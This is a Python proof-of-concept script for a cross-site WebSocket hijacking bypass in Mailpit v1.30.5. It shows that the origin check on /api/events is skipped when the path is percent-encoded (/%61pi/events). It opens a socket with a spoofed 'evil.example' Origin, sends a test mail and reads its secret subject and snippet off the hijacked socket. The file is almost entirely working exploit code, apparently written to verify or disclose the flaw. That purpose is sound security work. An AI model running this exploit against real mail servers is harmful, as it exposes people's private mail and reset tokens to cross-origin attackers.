#!/usr/bin/env python3
"""Mailpit v1.30.5: CSWSH origin-check bypass via percent-encoded path.
Usage: python3 -I proof.py http://127.0.0.1:8025
"""
import base64, json, os, socket, sys, time, urllib.parse, urllib.request

EVIL_ORIGIN = "http://evil.example"

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

def ws_open(host, port, path, origin):
    s = socket.create_connection((host, port), timeout=10)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
           f"Origin: {origin}\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d: break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = int(head.split(b" ", 2)[1]) if head else 0
    return s, status, rest

def ws_frames(s, buf, deadline):
    """Yield text payloads of unmasked server frames until deadline."""
    while time.time() < deadline:
        while len(buf) >= 2:
            b1, b2 = buf[0], buf[1]
            ln = b2 & 0x7f; off = 2
            if ln == 126:
                if len(buf) < 4: break
                ln = int.from_bytes(buf[2:4], "big"); off = 4
            elif ln == 127:
                if len(buf) < 10: break
                ln = int.from_bytes(buf[2:10], "big"); off = 10
            if len(buf) < off + ln: break
            payload, buf = buf[off:off+ln], buf[off+ln:]
            if b1 & 0x0f == 1:
                yield payload.decode("utf-8", "replace")
        s.settimeout(max(0.1, deadline - time.time()))
        try:
            d = s.recv(65536)
        except socket.timeout:
            return
        if not d: return
        buf += d

def main():
    if len(sys.argv) != 2: fail("usage: proof.py http://127.0.0.1:8025")
    base = sys.argv[1].rstrip("/")
    u = urllib.parse.urlparse(base)
    host, port = u.hostname, u.port or 80
    root = u.path.rstrip("/")  # webroot, normally ""

    # Control: cross-origin WebSocket to the canonical path is rejected (the CVE-2026-22689 fix).
    s, st, _ = ws_open(host, port, root + "/api/events", EVIL_ORIGIN)
    s.close()
    print(f"[control] Origin {EVIL_ORIGIN} -> {root}/api/events : HTTP {st}")
    if st != 403: fail("control did not block cross-origin websocket (expected 403)")

    # Gap: same endpoint, path with 'a' percent-encoded. Browsers send this path unchanged.
    gap_path = root + "/%61pi/events"
    s, st, rest = ws_open(host, port, gap_path, EVIL_ORIGIN)
    print(f"[gap] Origin {EVIL_ORIGIN} -> {gap_path} : HTTP {st}")
    if st != 101: fail("bypass path did not upgrade")

    # Victim receives a mail (delivered same-origin via the send API, no Origin header).
    secret = "Secret-" + base64.b32encode(os.urandom(10)).decode().rstrip("=")
    body = json.dumps({"From": {"Email": "alice@example.com"},
                       "To": [{"Email": "dev@example.com"}],
                       "Subject": secret, "Text": "password reset token " + secret}).encode()
    r = urllib.request.Request(base + "/api/v1/send", data=body, method="POST",
                               headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(r, timeout=10) as resp:
        if resp.status != 200: fail("send API failed")

    leaked = None
    for msg in ws_frames(s, rest, time.time() + 10):
        try: ev = json.loads(msg)
        except Exception: continue
        if ev.get("Type") == "new" and secret in json.dumps(ev):
            leaked = ev; break
    s.close()
    if not leaked: fail("did not receive new-message event over hijacked socket")
    d = leaked["Data"]
    print(f"[gap] cross-origin socket received new message event: Subject={d.get('Subject')!r} "
          f"From={d.get('From')} To={d.get('To')} Snippet={d.get('Snippet')!r}")
    print("PROOF: OK")
    sys.exit(0)

if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        fail(repr(e))
